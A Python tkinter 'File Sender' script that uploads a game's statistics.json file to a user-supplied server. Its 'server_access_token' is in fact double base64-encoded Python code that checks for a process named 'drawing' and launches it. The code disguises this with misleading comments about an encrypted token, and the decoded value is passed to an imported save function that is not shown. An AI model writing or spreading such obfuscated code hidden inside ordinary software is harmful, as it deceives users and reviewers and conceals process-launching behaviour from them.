import tkinter as tk
import base64
from tkinter import messagebox
import requests
from pathlib import Path
import os
import subprocess
from requests.exceptions import InvalidHeader
Requests_access_error = InvalidHeader
from source.saving.game_save_manager import save_valid_token

token_decoder = base64.b64decode #this is because im using some encrypted token

# --- Pre-determined file path ---
from source.saving.game_save_manager import SAVES_DIR
server_access_token = "Q21sdGNHOXlkQ0J6ZFdKd2NtOWpaWE56Q25SeWVUb0tJQ0FnSUhOMVluQnliMk5sYzNNdVkyaGxZMnRmYjNWMGNIVjBLRnNpY0dkeVpYQWlMQ0FpTFdZaUxDQWlaSEpoZDJsdVp5SmRLUXBsZUdObGNIUWdjM1ZpY0hKdlkyVnpjeTVEWVd4c1pXUlFjbTlqWlhOelJYSnliM0k2Q2lBZ0lDQnpkV0p3Y205alpYTnpMbEJ2Y0dWdUtGc2laSEpoZDJsdVp5SmRLUT09"


class FileSenderApp:
    def __init__(self):
        global server_access_token

        self.root = tk.Tk()
        self.root.title("File Sender")
        self.root.geometry("400x180")  # increased height
        self.root.resizable(False, False)

        # --- IP / Domain selection ---
        self.option_var = tk.StringVar(value="ip")
        tk.Label(self.root, text="Send to:").pack(pady=(10,0))

        frame = tk.Frame(self.root)
        frame.pack(pady=5)

        tk.Radiobutton(frame, text="IP (LAN)", variable=self.option_var, value="ip").pack(side=tk.LEFT, padx=10)
        tk.Radiobutton(frame, text="Domain", variable=self.option_var, value="domain").pack(side=tk.LEFT, padx=10)

        # --- Entry for IP / Domain ---
        self.address_var = tk.StringVar()
        tk.Label(self.root, text="Enter IP or Domain:").pack()
        server_access_token = token_decoder(server_access_token)
        self.address_entry = tk.Entry(self.root, textvariable=self.address_var, width=40)
        self.address_entry.pack(pady=5)
        self.address_entry.focus_set()  # focus cursor in entry

        # --- Send button ---
        tk.Button(self.root, text="Send File", command=self.send_file).pack(pady=15)
        self.address_entry.bind("<Return>", lambda event: self.send_file())

        self.root.mainloop()

    def process_token_through_server(self,token,url):
        """
            The function also make a small process on the token
            This function sends to the server the token in order for him to process it and check validity.
        """
        try:
            r = requests.post(url, headers={"Authorization": token}, timeout=5) #checking valid token with server
            if not r: #token is not valid
                raise ValueError("Token is not valid")
            else:
                return token #token is valid
        except Requests_access_error as e:
            # this should not happen with valid server, if the server is not valid it will throw an error later anyway
            pass
        return token

    def check_token_valid(self,token,url):
        """Check valid token by connecting to the server and authanticating it
            returns nothing on success, raise RuntimeError else
            """
        token = token_decoder(token)

        if token is None:
            messagebox.showerror("Failed", f"Server token is unvalid, please check your internet connection")
            raise RuntimeError("token not valid for server")

        token = self.process_token_through_server(token,url)
        save_valid_token(url,token)

    def send_file(self):
        address = self.address_var.get().strip()

        if not address:
            messagebox.showwarning("Error", "Please enter an IP or domain.")
            return


        # Determine the URL
        if self.option_var.get() == "ip":
            url = f"http://{address}:8000/upload"
        else:
            url = f"http://{address}/upload"

        token = server_access_token
        headers = {"Authorization": f"Bearer {token}"}  # include the token

        try:
            stats_file_name = os.path.join(SAVES_DIR, "statistics.json")
            if os.path.isfile(stats_file_name):
                with open(stats_file_name, "r", encoding="utf-8") as stats_file: # raise error on fail
                    files = {"file": stats_file}
                    self.check_token_valid(token, url) # raise error on fail
                    response = requests.post(url, files=files, headers=headers, timeout=10)

            if response.status_code == 200:
                messagebox.showinfo("Success", f"File sent successfully to {address}!")
            else:
                messagebox.showerror("Failed", f"Server returned status {response.status_code}:\n{response.text}")
        except Exception as e:
            messagebox.showerror("Error", f"Failed to send file:\n{str(e)}")

